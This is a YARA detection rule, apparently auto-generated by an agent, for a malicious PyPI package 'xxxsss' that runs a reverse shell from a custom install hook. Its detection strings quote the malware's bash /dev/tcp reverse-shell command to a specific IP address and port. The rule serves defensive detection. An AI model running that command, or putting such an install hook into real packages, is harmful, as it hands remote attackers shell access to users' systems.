rule CMP198_PyPI_reverse_shell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "1693e6f296950980546f367bf310526a1328530b35b1687196616f1607650cdc"
        package = "xxxsss==0.1.0"
        behavior = "reverse_shell"
    strings:
        $ioc0 = "114.116.119.253" ascii wide nocase
        $ioc0_b64 = "114.116.119.253" base64
        $near0 = "os.system(\"bash -c 'bash -i >& /dev/tcp/114.116.119.253/7888 <&1" ascii
        $near1 = "install.run(self)" ascii
        $near2 = "name='xxxsss'," ascii
        $near3 = "\"\"\"Custom installation command to run custom code after install." ascii
        $near4 = "version='0.1.0'," ascii
        $near5 = "description='A brief description of your package'," ascii
        $near6 = "author='boogipop'," ascii
        $near7 = "author_email='your.email@example.com'," ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 6 of ($near*))
}
